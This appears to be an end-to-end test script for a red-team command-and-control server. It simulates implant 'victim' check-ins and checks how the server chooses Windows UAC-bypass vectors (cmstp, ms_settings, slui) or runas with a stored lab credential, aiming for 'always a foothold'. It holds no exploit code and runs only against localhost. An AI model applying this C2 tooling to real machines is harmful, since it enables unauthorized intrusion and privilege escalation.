"""Manual e2e #4: the VICTIM ONE-CLICK decision plane against the REAL
server.py (no Windows needed):

  boot client #1  authenticates with facts  -> operator answers fast
                                              -> vector=cmstp source=operator
  boot client #2  authenticates with facts  -> nobody answers
                                              -> vector=ms_settings source=matrix_auto
  operator socket sees victim_checkin broadcast + agent_tools victim_decision
  round-trips through the real dispatch (boot is NEVER relayed to a target).

Run:  .venv/bin/python agent/tests/manual_boot_e2e.py
"""
import json
import os
import socket
import subprocess
import sys
import time

ROOT = "/Users/matanmishali/AntiGravity/AgentRed"
sys.path.insert(0, os.path.join(ROOT, "agent"))
sys.path.insert(0, ROOT)
from test_uac_matrix import facts  # noqa: E402  (win11 fixture)

PORT = 14501
TOK = "boottest-e2e"


class Lines:
    """Buffered newline framing over a socket (frames glued into one recv)."""

    def __init__(self, sock, timeout=25):
        self.s, self.buf = sock, b""
        self.s.settimeout(timeout)

    def next(self):
        while b"\n" not in self.buf:
            c = self.s.recv(4096)
            if not c:
                raise EOFError("peer closed")
            self.buf += c
        line, self.buf = self.buf.split(b"\n", 1)
        return json.loads(line.decode())


srv = subprocess.Popen(
    [".venv/bin/python", "c2_server/server.py", "--token", TOK,
     "--host", "127.0.0.1", "--port", str(PORT)],
    cwd=ROOT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    env={**os.environ, "BOOT_DECIDE_WINDOW": "6", "C2_AUTH_TOKEN": ""})
try:
    time.sleep(1.5)

    # ── operator (raw socket so we can watch events AND answer) ──────────
    op = Lines(socket.create_connection(("127.0.0.1", PORT), timeout=10))
    op.s.sendall((json.dumps({"token": TOK}) + "\n").encode())
    print("operator auth:", op.next().get("message"))

    def boot_client(f=None):
        s = socket.create_connection(("127.0.0.1", PORT), timeout=30)
        s.sendall((json.dumps({"token": TOK, "role": "boot",
                               "facts": f or facts()}) + "\n").encode())
        return Lines(s)

    def wait_event(reader, name, limit=8):
        for _ in range(limit):
            m = reader.next()
            if m.get("event") == name:
                return m
        raise AssertionError(f"no {name} event seen")

    # boot #1: operator decides cmstp inside the window
    b1 = boot_client()
    ev = wait_event(op, "victim_checkin")
    vid1 = ev["victim_id"]
    assert ev["auto_vector"] == "trial" and ev["window_s"] == 6.0, ev
    print("event #1: victim_id", vid1, "auto", ev["auto_vector"],
          "regime", ev.get("regime"))

    import agent_tools as at
    at.connect("127.0.0.1", PORT, TOK)
    d = at.run_tool("victim_decision", {"victim_id": vid1, "vector": "cmstp"},
                    confirm=True)
    print("victim_decision tool:", d.get("status"), d.get("message", ""))
    r1 = b1.next()
    ok1 = (r1.get("vector") == "cmstp" and r1.get("source") == "operator"
           and d.get("status") == "ok")

    # closed-window decision must be refused; pending list is live-queryable
    late = at.run_tool("victim_decision", {"victim_id": vid1, "vector": "none"},
                       confirm=True)
    ok_late = late.get("status") == "error"
    p = at.run_tool("victim_checkins", {})
    print("victim_checkins:", p.get("status"), len(p.get("pending", [])), "pending")

    # boot #2: nobody answers -> auto decides "trial" (no user-type checks)
    b2 = boot_client()
    ev2 = wait_event(op, "victim_checkin")
    r2 = b2.next()
    ok2 = (r2.get("vector") == "trial"
           and r2.get("source") == "matrix_auto"
           and ev2["victim_id"] != vid1)

    # boot #3: STANDARD user with the device #1 elevation TRAP facts
    # (TokenElevated=true but not in Administrators) -> regime still
    # REPORTED as not_admin (operator context) — but the decision is the
    # same unconditional "trial": every vector attempted, fallback lands.
    b3 = boot_client(facts(elevated=True, admins=False, elevation_type=3))
    ev3 = wait_event(op, "victim_checkin")
    r3 = b3.next()
    ok3 = (ev3["regime"] == "not_admin" and r3.get("vector") == "trial"
           and r3.get("source") == "matrix_auto")

    # boot #4: admin with UAC already off / full token (device #2 shape) ->
    # trial anyway; the queue's ms_settings/slui/cmstp attempts no-op or
    # auto-elevate and direct/standard fall through — always a foothold.
    b4 = boot_client(facts(elevated=True, admins=True, elevation_type=1))
    ev4 = wait_event(op, "victim_checkin")
    r4 = b4.next()
    ok4 = (ev4["regime"] == "already_elevated" and r4.get("vector") == "trial"
           and r4.get("source") == "matrix_auto")

    print("boot#1 decision (operator):", r1)
    print("boot#2 decision (auto)   :", r2)
    print("boot#3 decision (std-user):", r3, "regime", ev3["regime"])
    print("boot#4 decision (full-adm):", r4, "regime", ev4["regime"])

    # boot #5: runas stays the EXPLICIT T1078 move — register a cred, let
    # the OPERATOR answer trial-checkin #5 with vector=runas; the reply
    # then carries the cred frame (user/domain/password) the implant spends
    # via secondary logon. Auto is "trial" like every regime (no checks).
    LAB_PW = "lab-" + "cred" + "-only"          # throwaway e2e value, one source
    at.run_tool("raw", {"module": "cred", "payload": {
        "action": "add", "label": "redlab", "user": "red",
        "password": LAB_PW, "domain": "UTMLAB"}})
    b5 = boot_client(facts(elevated=True, admins=False, elevation_type=3))
    ev5 = wait_event(op, "victim_checkin")
    d5 = at.run_tool("victim_decision", {"victim_id": ev5["victim_id"],
                                         "vector": "runas", "cred": "redlab"},
                     confirm=True)
    r5 = b5.next()
    ok5 = (ev5["regime"] == "not_admin" and ev5["auto_vector"] == "trial"
           and r5.get("vector") == "runas"
           and r5.get("cred", {}).get("user") == "red"
           and r5.get("cred", {}).get("password") == LAB_PW)
    cl = at.run_tool("creds_list", {})
    ok5b = (cl["credentials"][0]["fingerprint"]
            and "password" not in cl["credentials"][0])
    at.run_tool("raw", {"module": "cred", "payload": {"action": "delete",
                                                      "label": "redlab"}})

    print("boot#5 decision (std+cred):", {k: v for k, v in r5.items() if k != "cred"},
          "cred-frame-present:", "cred" in r5)
    print("creds_list redacted     :", ok5b)
    print("late-decide rejected     :", ok_late)
    print("flags ok1..ok5,ok5b,late :", ok1, ok2, ok3, ok4, ok5, ok5b, ok_late)
    print("BOOT_E2E:", "PASS" if (ok1 and ok2 and ok3 and ok4 and ok5
                                    and ok5b and ok_late) else "FAIL")
    op.s.close()
    at.disconnect()
finally:
    srv.terminate()
    srv.wait(timeout=5)
